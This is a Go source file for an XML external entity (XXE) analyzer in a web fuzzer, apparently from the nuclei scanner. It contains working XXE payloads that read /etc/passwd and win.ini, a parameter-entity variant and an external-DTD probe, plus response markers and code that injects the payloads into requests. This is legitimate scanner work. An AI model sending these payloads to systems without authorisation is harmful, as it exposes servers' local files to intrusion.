// Package xxe implements an XML external entity (XXE) injection analyzer for
// the fuzzer.
//
// The analyzer sends XML documents that declare an external entity, and reports
// a hit when the response shows the entity was resolved: the contents of a
// well-known local file, or a parser error that says it tried and failed to
// load the entity the document named. Detection is in-band only — the evidence
// is read from the response, not from an out-of-band callback — so it needs
// nothing on the target side and a local server is enough to test it.
package xxe

import (
	"errors"
	"mime"
	"net/url"
	"strconv"
	"strings"

	"github.com/projectdiscovery/nuclei/v3/pkg/fuzz"
	"github.com/projectdiscovery/nuclei/v3/pkg/fuzz/analyzers"
	"github.com/projectdiscovery/nuclei/v3/pkg/fuzz/component"
	"github.com/projectdiscovery/nuclei/v3/pkg/fuzz/dataformat"
	"github.com/projectdiscovery/nuclei/v3/pkg/utils/httpbody"
	"github.com/projectdiscovery/retryablehttp-go"
)

const analyzerName = "xxe"

// errNoRequest is returned when the generated request the analyzer was given has
// no request to rebuild.
var errNoRequest = errors.New("the generated request carries no request")

// Analyzer implements the analyzers.Analyzer interface for XXE.
type Analyzer struct{}

var _ analyzers.Analyzer = &Analyzer{}

func init() {
	analyzers.RegisterAnalyzer(analyzerName, &Analyzer{})
}

func (a *Analyzer) Name() string {
	return analyzerName
}

func (a *Analyzer) ApplyInitialTransformation(data string, params map[string]interface{}) string {
	return analyzers.ApplyPayloadTransformations(data)
}

// probe is one XML document and the entity it declares, so a response can be
// tied to the document that asked for it.
type probe struct {
	document string
	entity   string
}

// probes are the documents the analyzer sends. The first ones read a local file
// that exists on most systems, so the response itself carries the proof; the
// last one asks for a host that cannot be resolved, which a parser reports in
// its error when it tries.
var probes = []probe{
	{
		document: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`,
		entity:   "file:///etc/passwd",
	},
	{
		document: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><r>&xxe;</r>`,
		entity:   "file:///c:/windows/win.ini",
	},
	{
		// the entity in an attribute, which some parsers only resolve there
		document: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r a="&xxe;"/>`,
		entity:   "file:///etc/passwd",
	},
	{
		// a parameter entity, for parsers that only resolve those
		document: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY % p SYSTEM "file:///etc/passwd"> %p;]><r/>`,
		entity:   "file:///etc/passwd",
	},
	{
		// an external DTD that cannot be resolved: a parser that tries says so
		document: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r SYSTEM "http://xxe-canary.invalid/xxe.dtd"><r/>`,
		entity:   "http://xxe-canary.invalid/xxe.dtd",
	},
}

// fileMarkers are strings that only appear when a local file was read into the
// response: the passwd database and the Windows INI file the probes ask for.
var fileMarkers = []string{
	"root:x:0:0:",
	"root:*:0:0:",
	"daemon:x:1:1:",
	"; for 16-bit app support",
	"[fonts]",
	"[extensions]",
}

// resolutionErrors are the errors a parser reports when it tried to load the
// entity or the DTD the document named and could not. They say the declaration
// was resolved rather than rejected, which is what an XXE needs.
var resolutionErrors = []string{
	"failed to load external entity",
	"could not load external entity",
	"unable to resolve external",
	"no protocol handler for",
	"failed to load external dtd",
	"unable to open external",
}

// MatchXXE reports the evidence that the external entity the document named was
// resolved, and whether the response carries any. It is exported and pure for
// unit-testing without a network.
//
// A rejection is not evidence: a parser that refuses the document outright
// ("doctype is not allowed", "entity is not defined", "external entity
// resolution is disabled") never tried to load anything, and reporting it would
// turn every hardened endpoint into a finding.
func MatchXXE(body, entity string) (string, bool) {
	if body == "" {
		return "", false
	}
	for _, marker := range fileMarkers {
		if strings.Contains(body, marker) {
			return "a local file was read into the response (" + strconv.Quote(marker) + ")", true
		}
	}
	// a response that carries the document itself is the payload written back,
	// not the parser's answer: only the reflection of the declaration is
	// checked, so an HTML error page that wraps a parser error still counts
	if entity != "" && strings.Contains(body, "<!ENTITY xxe SYSTEM \""+entity+"\"") {
		return "", false
	}
	// the error has to be about the entity this document named: a parser error
	// about some other file, or a page that prints its own, is not this request's
	if entity != "" && !namesEntity(body, entity) {
		return "", false
	}
	lower := strings.ToLower(body)
	for _, marker := range resolutionErrors {
		if strings.Contains(lower, marker) {
			return "the parser tried and failed to load the external entity (" + strconv.Quote(marker) + ")", true
		}
	}
	return "", false
}

// namesEntity reports whether body names entity as a whole: an error about
// file:///etc/passwd.bak is about another file, and a substring match would
// report it as this document's answer.
func namesEntity(body, entity string) bool {
	for offset := 0; ; {
		index := strings.Index(body[offset:], entity)
		if index < 0 {
			return false
		}
		end := offset + index + len(entity)
		if end == len(body) || !isPathByte(body[end]) {
			return true
		}
		offset = end
	}
}

// isPathByte reports whether b continues a path or a host name, which makes the
// entity that ends before it a different one.
func isPathByte(b byte) bool {
	switch {
	case b >= 'a' && b <= 'z', b >= 'A' && b <= 'Z', b >= '0' && b <= '9':
		return true
	}
	return strings.IndexByte("./-_~:@%", b) >= 0
}

// Analyze sends XXE documents and reports whether the response shows an
// external entity was resolved.
func (a *Analyzer) Analyze(options *analyzers.Options) (bool, string, error) {
	if options == nil || options.FuzzGenerated.Component == nil || options.HttpClient == nil {
		return false, "", nil
	}
	gr := options.FuzzGenerated

	defer func() {
		_ = gr.Component.SetValue(gr.Key, gr.OriginalValue)
	}()

	// A response that already carries a file marker or a resolution error before
	// any document was sent says nothing about this request: the page may print
	// its own errors, or hold a copy of the file for other reasons.
	baselineBody, err := analyzers.SendValueAndReadBody(options, gr.OriginalValue)
	if err != nil {
		return false, "", err
	}
	if _, matched := MatchXXE(baselineBody, ""); matched {
		return false, "", nil
	}

	for _, p := range probes {
		body, err := a.send(options, p.document)
		if err != nil {
			continue
		}
		if evidence, matched := MatchXXE(body, p.entity); matched {
			return true, "xxe: " + evidence + " via payload " + strconv.Quote(p.document), nil
		}
	}
	return false, "", nil
}

// send puts document in the request and returns the response body.
//
// An XML body is replaced whole: the body component replaces the value of one
// field, and a document whose declaration and DOCTYPE were placed inside that
// field is not a document a parser accepts at all ("XML or text declaration not
// at start of entity"). Any other body — a form, a JSON document — keeps the
// field replacement the fuzzer selected, and a parameter or a header is fuzzed
// in place, because there the target's own parser builds the document around
// the payload.
func (a *Analyzer) send(options *analyzers.Options, document string) (string, error) {
	gr := options.FuzzGenerated
	if !isXMLBody(gr) {
		// a form encoder writes a value as it stands, so the ampersand of an
		// entity reference would split the field: the document is escaped here,
		// and the field the target decodes is the whole document again
		value := document
		if isFormBody(gr) {
			value = url.QueryEscape(document)
		}
		return analyzers.SendValueAndReadBody(options, value)
	}

	request, err := documentRequest(gr.Request, document)
	if err != nil {
		return "", err
	}
	options.RateLimit()
	_, body, err := analyzers.DoAndReadBodyWithin(options.HttpClient, request, options.ProbeTimeout)
	return body, err
}

// dataFormatReporter is implemented by a component that knows which encoder its
// values are written back with.
type dataFormatReporter interface {
	DataFormat() string
}

// isFormBody reports whether the fuzzed component is a form body, whose encoder
// writes a value without escaping it.
//
// The component's own choice decides it: a body it parsed as JSON or XML is
// escaped by that encoder, so escaping it here first would send "%3C%3Fxml" as
// the value. Only a body the component parsed as a form, or one it could not
// classify at all, is escaped for a form.
func isFormBody(gr fuzz.GeneratedRequest) bool {
	if gr.Component == nil || gr.Component.Name() != component.RequestBodyComponent || gr.Request == nil {
		return false
	}
	if reporter, ok := gr.Component.(dataFormatReporter); ok {
		switch reporter.DataFormat() {
		case dataformat.FormDataFormat:
			return true
		case "":
			// nothing to go on: fall back to the shape of the body below
		default:
			return false
		}
	}
	body, err := httpbody.View(gr.Request)
	if err != nil {
		return false
	}
	return component.IsFormBody(gr.Request.Header.Get("Content-Type"), string(body))
}

// isXMLBody reports whether the fuzzed component is a body that holds an XML
// document, which is the one case where the document, rather than a field of it,
// is what the request carries.
func isXMLBody(gr fuzz.GeneratedRequest) bool {
	if gr.Component == nil || gr.Component.Name() != component.RequestBodyComponent || gr.Request == nil {
		return false
	}
	declared := gr.Request.Header.Get("Content-Type")
	if strings.Contains(strings.ToLower(declared), "xml") {
		return true
	}
	// a body the request declares as something else is left to that type: an
	// endpoint written for text/plain can reject a document sent as XML, and the
	// declared type and body are the target's own
	if strings.TrimSpace(declared) != "" {
		return false
	}
	body, err := httpbody.View(gr.Request)
	if err != nil {
		return false
	}
	trimmed := strings.TrimSpace(string(body))
	return strings.HasPrefix(trimmed, "<?xml") || strings.HasPrefix(trimmed, "<!DOCTYPE") ||
		(strings.HasPrefix(trimmed, "<") && strings.HasSuffix(trimmed, ">"))
}

// withUTF8Charset returns contentType with its charset parameter set to utf-8,
// and whether it declared one. The media type is parsed rather than rewritten
// with a pattern, so a parameter value that happens to contain "charset=" (an
// action URL, say) is left as it is.
func withUTF8Charset(contentType string) (string, bool) {
	mediaType, params, err := mime.ParseMediaType(contentType)
	if err != nil {
		if strings.Contains(strings.ToLower(contentType), "charset=") {
			return "application/xml; charset=utf-8", true
		}
		return "", false
	}
	if _, ok := params["charset"]; !ok {
		return "", false
	}
	params["charset"] = "utf-8"
	rewritten := mime.FormatMediaType(mediaType, params)
	if rewritten == "" {
		return "application/xml; charset=utf-8", true
	}
	return rewritten, true
}

// documentRequest returns a copy of request whose body is document. The body is
// installed through httpbody.SetString so a retry sends the document again
// rather than the exhausted body of the first attempt.
func documentRequest(request *retryablehttp.Request, document string) (*retryablehttp.Request, error) {
	if request == nil {
		return nil, errNoRequest
	}
	cloned := request.Clone(request.Context())
	httpbody.SetString(cloned, document)
	// an endpoint can require the media type it was written for, and text/xml or
	// application/soap+xml is as much XML as application/xml: only a body without
	// one gets the generic type
	if contentType := cloned.Header.Get("Content-Type"); !strings.Contains(strings.ToLower(contentType), "xml") {
		cloned.Header.Set("Content-Type", "application/xml")
	} else if rewritten, ok := withUTF8Charset(contentType); ok {
		// the probe is UTF-8, so a charset the request declared is corrected
		// rather than kept: a parser told to read UTF-16 rejects a UTF-8 document
		// before it resolves anything
		cloned.Header.Set("Content-Type", rewritten)
	}
	cloned.Header.Set("Content-Length", strconv.Itoa(len(document)))
	return cloned, nil
}
